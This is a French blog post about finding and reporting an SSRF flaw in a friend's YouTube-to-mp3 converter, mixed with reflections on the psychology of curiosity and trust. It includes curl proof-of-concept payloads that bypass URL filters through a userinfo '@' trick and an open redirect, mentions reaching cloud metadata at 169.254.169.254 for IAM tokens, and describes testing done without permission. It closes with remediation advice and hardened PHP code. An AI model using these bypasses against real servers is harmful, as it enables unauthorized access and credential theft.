---
title: "Une SSRF entre amis, ou la psychologie du serveur trop confiant"
description: "Comment une URL un peu tordue a transformé le serveur d'un pote en agent de voyage, et ce que la psychologie humaine a à voir là-dedans."
lang: fr
ref: ssrf-entre-amis
date: 2026-12-19 20:00:00 +0100
tags: [ssrf, web, psychologie]
---

Le 30 novembre, en fin d'après-midi, j'écoutais de la musique. Enfin, j'essayais. Mon site de conversion YouTube vers mp3 ne répondait pas comme d'habitude. Un service tenu par un pote. Le genre de truc que tu utilises sans y penser, qui te sort un fichier et que tu refermes.

Sauf que je suis curieux. Je fouine, je regarde les requêtes qui partent, et je repère un formulaire qui envoie une URL complète. Le site la prend, va chercher la vidéo côté serveur, et me renvoie un mp3. Un paramètre `url=`, un POST, une route un peu bizarre.

Et là, mon cerveau s'arrête. *Pourquoi le site a besoin de mon URL ?*

La théorie du déficit d'information de Loewenstein (1994) dit un truc très simple : la curiosité n'est pas une envie, c'est un manque. Le cerveau supporte mal de savoir qu'une pièce lui manque, et il dépense une énergie disproportionnée pour combler le trou. Moi, je voulais juste écouter ma musique. À partir du moment où j'ai vu ce paramètre, je n'écoutais plus rien.

## Le test du webhook

Un webhook, c'est le plus vieil outil du monde : une URL qui note chaque passage. Une boîte aux lettres avec une caméra. Si quelqu'un vient frapper, tu as l'heure, et l'IP de ton visiteur.

J'en ouvre un, je fabrique la requête, j'envoie :

```bash
curl -i -X POST https://<le-site>/<endpoint> \
  --data-urlencode "url=https://www.youtube.com@webhook.site/<mon-id>/test" \
  --data "format=mp3&lang=fr&subscribed=false"
```

L'astuce tient dans l'URL : `https://www.youtube.com@webhook.site/<mon-id>/test`.

Dans une URL, tout ce qui est avant le `@` est un nom d'utilisateur, le *userinfo*. L'hôte, c'est ce qui vient après. Le serveur n'a donc jamais appelé YouTube. Il a appelé mon webhook, avec ses propres pieds, sa propre IP. Et sur le tableau de bord, une requête est apparue.

![Ce que le filtre voit, et ce que le serveur voit vraiment]({{ '/assets/img/ssrf-userinfo.gif' | relative_url }})

Quelques minutes plus tard, j'envoyais le curl à mon pote. Avec le lien PortSwigger et un « je te dis ça pour que tu puisses fix, passe une bonne soirée ».

## SSRF, la version courte

Le nom fait peur : *Server-Side Request Forgery*. En vrai, c'est bête comme chou. Ton navigateur ne peut pas accéder à `localhost` sur la machine de ton pote, ni à son réseau interne. Le serveur, si. Et quand ce serveur accepte de faire la requête que tu lui demandes, tu empruntes sa carte d'accès.

C'est tout, une SSRF : le serveur devient tes jambes à l'intérieur. Tu ne casses pas la porte, tu tends un mot au gardien qui a le badge.

![Schéma : le serveur, le filtre et la zone de confiance]({{ '/assets/img/ssrf-cover.png' | relative_url }})

Le vrai sujet, c'est où se retrouvent tes jambes. Le serveur est dans le réseau interne, derrière le pare-feu, là où vivent les trucs auxquels personne ne demande de mot de passe parce que « c'est en interne » :

- des interfaces d'administration en `localhost` qui n'ont jamais eu besoin de login ;
- des bases de données et des caches exposés sur le réseau local ;
- des API internes qui font confiance à l'IP source ;
- et le trésor du cloud : `169.254.169.254`, le service de métadonnées. Sur une config d'instance un peu vieille, il rend des jetons d'accès IAM. Avec une SSRF, ces jetons peuvent sortir.

Ce qui m'intéresse ici, ce n'est pas la liste, c'est le mécanisme mental derrière. Un pare-feu, c'est un videur : il contrôle ceux qui entrent de l'extérieur. Le serveur, lui, a un badge. Nous autres humains faisons exactement pareil : le biais d'endogroupe, ce réflexe qui juge digne de confiance ce qui vient de « chez nous ». Le réseau fait confiance à son intérieur, le serveur fait confiance à une chaîne de caractères, et nous faisons confiance à ce qui ressemble à un nom connu.

Une SSRF, c'est de la manipulation de confiance appliquée à une machine.

## La psychologie de l'aveu

Vient le moment d'envoyer le truc. 17h58, j'hésite deux secondes. Pas sur la légalité, sur le relationnel : comment mon pote va le prendre ?

Parce qu'un rapport de bug, c'est un jugement déguisé en cadeau. Tu dis à quelqu'un que le truc qu'il a construit pendant des mois a un trou. Le cerveau du destinataire se met en défense avant même d'avoir fini de lire.

Alors j'ai emballé ça façon pote : le curl, le lien, la phrase qui dit que c'est pour aider. Zéro jugement, zéro donnée piquée, un PoC minimal qui dit juste « tes servs vont sur mon webhook ». La preuve, c'est le webhook. Pas besoin de capture d'écran.

Il répond à 23h29 :

> **le dev, 30/11, 23h29**
>
> yo mon bro ! ça va tranquille et toi ? woow bien vu, ça doit faire un moment que c'est là… j'ai mis une fonction de contrôle, si jamais tu réutilises à l'occase hésite pas à me dire ! merci beaucoup khey

Franchement, réflexe de patron : il remercie, il prend le truc au sérieux, il corrige, et il me dit de repasser s'il y a besoin. Y'a rien à redire. Ce qui m'a marqué, c'est plutôt moi : quand on répare tard, à froid, après la surprise, on fait au mieux avec ce qu'on a. Moi non plus je n'ai pas toujours relu toute la chaîne avant de dire « c'est bon, c'est fix ».

Le repère que je me suis gardé depuis : quand mon cerveau pense « ça devrait suffire », c'est le moment de tester. C'est le biais d'optimisme, celui qui nous fait croire qu'une correction tient parce qu'on l'a posée. Il est tellement universel que je préfère le prendre comme un signal d'alarme que comme un défaut. Et la porte qu'il a laissée ouverte, « dis-moi si tu repasses dessus », c'est exactement comme ça qu'un fix tient sur la durée.

![Autopsie de mon cerveau à 23h29]({{ '/assets/img/ssrf-brain.png' | relative_url }})

Et à 23h29, ma curiosité ne s'est pas éteinte. Elle s'est déplacée : « si c'est là depuis des mois, est-ce que c'est encore là ? ». Je me suis réveillé le lendemain avec une seule question en tête.

## Le matin du 1er, 8h47

Je relance. Le filtre bloque les IP directes, `127.0.0.1` et compagnie. C'est propre. Je tente plus indirect :

```bash
curl -X POST https://<le-site>/<endpoint> \
  --data-urlencode "url=https://<domaine-autorisé>/away.php?to=https://webhook.site/<mon-id>/bypass" \
  --data "format=mp3&lang=fr&subscribed=false"
```

Le domaine est dans la whitelist, le filtre est content. Sauf que la page `away.php`, c'est une redirection ouverte : le site autorisé répond « 302, va voir là-bas », et là-bas, c'est mon webhook.

Le serveur a suivi. Requête reçue.

![Diagramme animé : le bypass par redirection ouverte]({{ '/assets/img/ssrf-redirect.gif' | relative_url }})

Ce que ça dit : le filtre valide l'URL au moment de la saisie, mais c'est le client HTTP qui choisit où aller au moment de la requête. Deux instants, deux lectures de la même chaîne. C'est le vieux TOCTOU (*time of check, time of use*), version redirection.

La whitelist a vérifié le passeport à l'embarquement. Personne n'a regardé où l'avion se posait.

Et pour être honnête, c'est ce qu'on appelle une SSRF aveugle : on ne lit pas la réponse, on voit juste le serveur venir toquer. C'est tiré par les cheveux, comme disait mon message de l'époque. Mais c'est réel, et ça suffit pour une preuve.

## Jusqu'où je suis allé

Après ça, j'ai voulu voir si on pouvait lire des fichiers en interne, genre `file:///etc/passwd`. Non. Le WAF est agressif, les schémas exotiques ne passent pas, et le reste non plus. J'ai raconté tout ça à mon pote le jour même, tu as le dialogue plus haut.

C'est le moment de parler d'éthique. Ou plutôt de ce qui la fabrique : la confiance.

Sur le site d'un pote, je n'avais pas demandé la permission avant de tester. C'est une zone grise, et je le dis parce que c'est le vrai nœud de l'histoire. Un test sans autorisation reste un test sans autorisation. Ce qui a limité la casse, c'est trois choses : je n'ai rien exfiltré, je me suis arrêté à la preuve (un webhook qui bipe), et j'ai tout raconté en refermant la porte derrière moi, correctif compris.

Le frisson de la découverte ne vaut pas le droit de fouiller la maison de quelqu'un d'autre. Ce qui sépare le chercheur de l'intrus, ce n'est pas ce qu'il trouve, c'est ce qu'il en fait.

Et il y a l'autre versant : le droit de s'arrêter. Ma curiosité aurait pu me pousser à insister, à sortir les gros outils, à « juste vérifier si ». Elle a fait demi-tour. Pas par peur. Par respect.

## Comment fixer proprement

Mon pote a dit qu'il renforcerait quand il aurait un moment. Voilà ce que je lui ai proposé, et ce que je répéterais à n'importe qui :

1. **Ne pas accepter d'URL du tout, quand c'est possible.** Le plus solide : accepter un identifiant de vidéo et reconstruire l'URL côté serveur. Ce que tu ne laisses pas entrer, tu n'as pas à le filtrer.
2. **Whitelist stricte, pas liste noire.** Schéma `https`, hôte exact dans une liste finie, port autorisé. Pas de `contains('youtube.com')`. Une liste noire se contourne par des encodages, des variantes d'IP, des sous-domaines.
3. **Résoudre soi-même, une fois, et épingler.** Vérifier que toutes les IP résolues sont publiques, puis faire la requête sur cette IP précise en gardant le bon `Host` et le bon SNI. Sinon, le DNS est re-résolu entre la vérification et la requête : rebinding DNS, encore un TOCTOU.
4. **Ne pas suivre les redirections à l'aveugle.** Soit tu les coupes (`CURLOPT_FOLLOWLOCATION = false`), soit tu re-valides chaque `Location` comme une nouvelle URL, avec un maximum de trois sauts.
5. **Restreindre les schémas.** `https` uniquement. `file://`, `gopher://`, `dict://`, `ftp://` n'ont aucune raison d'être accessibles à un downloader.
6. **Filtrer la sortie.** Le service qui télécharge n'a pas besoin d'atteindre le réseau interne ni `169.254.169.254`. Un proxy sortant avec allowlist, et IMDSv2 côté cloud.
7. **Ne rien renvoyer de brut au client.** Moins tu rends de détails, moins une SSRF aveugle peut devenir une SSRF qui lit tout à ta place.

En PHP, la version « ce que j'aurais aimé voir dans le patch » ressemble à ça :

```php
<?php
// Le host est dans une allowlist stricte, et rien d'autre ne passe.
$allowed = ['www.youtube.com', 'youtu.be', 'm.youtube.com'];

function assert_safe_url(string $url): array {
    global $allowed;
    $p = parse_url($url);
    $host = strtolower($p['host'] ?? '');

    if (($p['scheme'] ?? '') !== 'https') throw new RuntimeException('schéma refusé');
    if (isset($p['user']) || isset($p['pass'])) throw new RuntimeException('userinfo refusé');
    if (!in_array($host, $allowed, true)) throw new RuntimeException('hôte refusé');

    $ips = gethostbynamel($host);  // + AAAA avec dns_get_record en vrai
    if (!$ips) throw new RuntimeException('DNS muet');
    foreach ($ips as $ip) {
        if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
            throw new RuntimeException('IP non publique refusée');
        }
    }
    return [$host, $ips[0]];
}

[$host, $ip] = assert_safe_url($_POST['url']);

$ch = curl_init($_POST['url']);
curl_setopt_array($ch, [
    CURLOPT_RESOLVE       => ["$host:443:$ip"],  // épingle l'IP validée (SNI + Host corrects)
    CURLOPT_FOLLOWLOCATION => false,             // pas de redirection en douce
    CURLOPT_PROTOCOLS      => CURLPROTO_HTTPS,   // https uniquement
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 10,
]);
```

Et si tu as vraiment besoin de suivre les redirections, tu ne laisses pas cURL le faire : tu lis l'en-tête `Location`, tu rappelles `assert_safe_url` dessus, et tu recommences, trois fois maximum.

## Ce qui reste

Mon pote n'a pas mal réagi. Il a vérifié, il a corrigé, il a relancé la conversation par un « ça va toi ? ». On n'a pas reparlé du bug après ça, on a parlé de tout et de rien. C'était la meilleure réaction possible, et je le remercie si jamais il lit ces lignes.

Ce que j'emporte de cette histoire, ce n'est pas une vulnérabilité. C'est une leçon de psycho appliquée : la sécurité, ce n'est pas une question de méchanceté, c'est une question de confiance mal placée.

Le serveur n'est pas méchant. Il est obéissant. Il n'a pas de mauvaises intentions. Il a juste appris à faire confiance à ce qu'on lui raconte dans une URL.

Un bug signalé, c'est un cadeau qu'on fait à quelqu'un. Le dire au bon moment, avec les bons mots, c'est le papier cadeau. Et recevoir ce cadeau sans monter sur ses grands chevaux, c'est peut-être le plus dur des deux.

La prochaine fois que vous verrez un champ qui prend une URL, posez-vous une seule question : où est-ce que ça finit, exactement ? Et la prochaine fois qu'un pote vous envoie un curl un dimanche soir, prenez-le comme ce que c'est : une main tendue. Serrez-la, corrigez à deux, et remerciez-le. Un bug, ça se partage. C'est comme ça qu'il devient moins grave.

**Pour aller plus loin**

- [PortSwigger : Server-side request forgery](https://portswigger.net/web-security/ssrf)
- [OWASP Top 10:2021, A10 : SSRF](https://owasp.org/Top10/en/A10_2021-Server-Side_Request_Forgery_(SSRF))
- [OWASP Cheat Sheet : SSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN : Server-Side Request Forgery (SSRF)](https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/SSRF)
- [CWE-918 : Server-Side Request Forgery](https://cwe.mitre.org/data/definitions/918.html)
- [ANSSI : Recommandations pour la mise en œuvre d'un site web (glossaire, PDF)](https://messervices.cyber.gouv.fr/documents-guides/anssi-guide-recommandations_mise_en_oeuvre_site_web_maitriser_standards_securite_cote_navigateur-v2.0.pdf)
- [Loewenstein (1994), The Psychology of Curiosity](https://doi.org/10.1037/0033-2909.116.1.75)
- [Biais d'optimisme (Wikipédia)](https://fr.wikipedia.org/wiki/Biais_d%27optimisme)
